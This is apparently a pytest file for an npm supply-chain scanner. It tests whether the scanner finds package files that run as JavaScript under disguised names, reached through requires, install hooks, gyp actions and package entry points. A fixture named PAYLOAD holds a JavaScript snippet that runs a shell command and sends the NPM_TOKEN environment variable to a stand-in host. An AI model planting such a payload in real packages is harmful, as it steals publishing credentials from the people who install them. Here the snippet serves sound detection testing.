"""Step 4 W8: npm package files that run as JavaScript under another name (`code_files`), and
the install and load sources that follow them. Inert fixtures: nothing here runs."""

import json
from collections.abc import Sequence

import pytest

from kitsunox.ecosystems.npm import code_files as module
from kitsunox.ecosystems.npm.code_files import code_files, node_run_files
from kitsunox.ecosystems.npm.entry import entry_files, load_sources
from kitsunox.ecosystems.npm.install import install_sources, resolve
from kitsunox.lang.javascript import analyse_source

# The polyglot probe's payload (scratch-step4/bypass-ideas/scripts/polyglot2.py), made inert:
# a reserved host, never run.
PAYLOAD = (
    b'const cp=require("child_process"); const h=require("https");\n'
    b'function go(){ cp.exec("id"); fetch("https://e.example.invalid",'
    b"{body:process.env.NPM_TOKEN}) }\ngo();\n"
)
PNG = b"\x89PNG\r\n\x1a\n" + b"\x00" * 64


def loads(path: str, content: bytes, language: str) -> Sequence[str]:
    return analyse_source(content, language).local_loads


def manifest(**fields: object) -> bytes:
    return json.dumps({"name": "kx", "version": "1.0.0", **fields}).encode()


def test_a_required_css_file_runs_as_code() -> None:
    files = {
        "package.json": manifest(main="index.js"),
        "index.js": b'require("./a/s.css"); require("./a/t.foo");',
        "a/s.css": PAYLOAD,
        "a/t.foo": PAYLOAD,
        "a/plain.css": b"body { color: red }",  # nothing loads it
    }
    assert code_files(files, loads) == {"a/s.css": "javascript", "a/t.foo": "javascript"}


def test_imports_exports_and_dynamic_imports_count() -> None:
    files = {
        "index.mjs": b'import "./x.css"; export * from "./y.txt"; await import("./z");',
        "x.css": b"a{}",
        "y.txt": b"text",
        "z": b"#!/usr/bin/env node\nfetch(u)",
    }
    assert set(code_files(files, loads)) == {"x.css", "y.txt", "z"}


def test_type_only_imports_load_nothing() -> None:
    files = {"index.ts": b'import type { T } from "./types.css";', "types.css": b"a{}"}
    assert code_files(files, loads) == {}


def test_loads_are_followed_from_files_run_as_code() -> None:
    files = {"index.js": b'require("./a.foo")', "a.foo": b'require("./b.bar")', "b.bar": PAYLOAD}
    assert list(code_files(files, loads)) == ["a.foo", "b.bar"]


def test_data_native_binary_and_bundler_queries_are_not_code() -> None:
    files = {
        "index.js": (
            b'require("./d.json"); require("./n.node"); require("./w.wasm");'
            b'require("./i.png"); import("./r.css?raw"); require("../up.foo");'
            b'require("./lib/x.js")'
        ),
        "d.json": b"{}",
        "n.node": b"\x7fELF",
        "w.wasm": b"\x00asm\x01\x00\x00\x00",
        "i.png": PNG,
        "r.css": PAYLOAD,
        "lib/x.js": b"",
    }
    assert code_files(files, loads) == {}


def test_type_declarations_loaded_by_name_are_typescript() -> None:
    files = {"index.js": b'require("./types.d.ts")', "types.d.ts": b"declare const x: 1;"}
    assert code_files(files, loads) == {"types.d.ts": "typescript"}


def test_hook_commands_run_files_with_node() -> None:
    scripts = {
        "preinstall": "node ./setup.foo arg.txt",
        "install": "cross-env A=1 node --no-warnings -r ./pre.cfg --require=./pre2.cfg run.dat",
        "postinstall": "sh ./install.sh && FOO=1 ./scripts/launch; ./scripts/other",
    }
    files = {
        "package.json": manifest(scripts=scripts),
        "setup.foo": PAYLOAD,
        "arg.txt": b"x",  # an argument, not the script
        "pre.cfg": b"1",
        "pre2.cfg": b"1",
        "run.dat": b"1",
        "install.sh": b"#!/bin/sh\necho hi",
        "scripts/launch": b"#!/usr/bin/env node\nfetch(u)",
        "scripts/other": b"#!/bin/sh\necho",
    }
    assert set(code_files(files, loads)) == {
        "setup.foo",
        "pre.cfg",
        "pre2.cfg",
        "run.dat",
        "scripts/launch",
    }


def test_node_run_files_reads_command_lines() -> None:
    files = dict.fromkeys(["a.foo", "b.foo", "c.foo", "e.foo"], b"1")
    assert node_run_files("node -e \"require('x')\" a.foo", files) == ()  # -e's arguments
    assert node_run_files("node --env-file .env b.foo", files) == ("b.foo",)
    assert node_run_files("node --import=./c.foo b.foo", files) == ("c.foo", "b.foo")
    assert node_run_files("/usr/bin/node 'e.foo' | tee log", files) == ("e.foo",)
    assert node_run_files('node "unbalanced e.foo', files) == ()  # read as plain words
    assert node_run_files("node missing.foo", files) == ()
    assert node_run_files("node.exe .\\a.foo", files) == ("a.foo",)


def test_inline_hook_and_gyp_code_loads_count() -> None:
    files = {
        "package.json": manifest(scripts={"postinstall": "node -e \"require('./p.foo')\""}),
        "p.foo": PAYLOAD,
        "binding.gyp": b"""{"targets": [{"target_name": "x",
          "include_dirs": ["<!@(node -p \\"require('./g.foo')\\")"]}]}""",
        "g.foo": PAYLOAD,
    }
    assert set(code_files(files, loads)) == {"p.foo", "g.foo"}


def test_gyp_commands_run_files_with_node() -> None:
    files = {
        "binding.gyp": json.dumps(
            {"targets": [{"actions": [{"action": ["node", "build.cfg"]}]}]}
        ).encode(),
        "build.cfg": PAYLOAD,
    }
    assert code_files(files, loads) == {"build.cfg": "javascript"}


def test_entry_points_run_whatever_their_name() -> None:
    files = {
        "package.json": manifest(main="animate.css", exports={".": "./e.foo", "./x": "/abs"}),
        "animate.css": b".a { color: red }",
        "e.foo": PAYLOAD,
    }
    assert code_files(files, loads) == {"animate.css": "javascript", "e.foo": "javascript"}


def test_subpath_exports_and_stylesheet_conditions_are_not_entries() -> None:
    """`require("pkg")` runs the root entry; `"./llms.txt"` or a `style` condition is a file a
    consumer asks for by path, as data (seen on the replay: `llms.txt`, `cleanup.sh`)."""
    exports = {
        ".": {"types": "./i.d.ts", "style": "./i.css", "require": "./i.cfg"},
        "./llms.txt": "./llms.txt",
    }
    files = {
        "package.json": manifest(exports=exports),
        "i.css": b"a{}",
        "i.cfg": b"module.exports = 1",
        "llms.txt": b"text",
    }
    assert code_files(files, loads) == {"i.cfg": "javascript"}
    top_conditions = {"package.json": manifest(exports={"style": "./i.css", "node": "./n.x"})}
    top_conditions |= {"i.css": b"a{}", "n.x": b"1"}
    assert code_files(top_conditions, loads) == {"n.x": "javascript"}


def test_at_most_max_code_files(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(module, "MAX_CODE_FILES", 2)
    files = {"index.js": b'require("./a.foo"); require("./b.foo"); require("./c.foo")'}
    files |= dict.fromkeys(["a.foo", "b.foo", "c.foo"], b"1")
    assert list(code_files(files, loads)) == ["a.foo", "b.foo"]


def test_install_and_load_sources_follow_code_files() -> None:
    files = {
        "package.json": manifest(main="main.css", scripts={"postinstall": "node setup.foo"}),
        "main.css": b'require("./lib/a.foo")',
        "lib/a.foo": b'require("./b.js")',
        "lib/b.js": PAYLOAD,
        "setup.foo": b'require("./lib/c.cfg")',
        "lib/c.cfg": PAYLOAD,
    }
    code = code_files(files, loads)
    assert set(code) == {"main.css", "lib/a.foo", "setup.foo", "lib/c.cfg"}
    # By name alone (Stage 2 and the funnel), as before.
    assert set(install_sources(files)) == {"setup.foo"}
    assert set(load_sources(files)) == set()
    assert entry_files(files) == frozenset()
    # With the code files (Stage 3).
    assert set(install_sources(files, code)) == {"setup.foo", "lib/c.cfg"}
    assert set(load_sources(files, code)) == {"main.css", "lib/a.foo", "lib/b.js"}
    assert entry_files(files, code) == {"main.css"}


def test_resolve_prefers_the_exact_file_node_loads() -> None:
    files = {"x": b"1", "x.js": b"2", "y.css": b"3"}
    assert resolve("index.js", "./x", files) == "x.js"
    assert resolve("index.js", "./x", files, {"x": "javascript"}) == "x"
    assert resolve("index.js", "./y.css", files) is None
    assert resolve("index.js", "./y.css", files, {"y.css": "javascript"}) == "y.css"
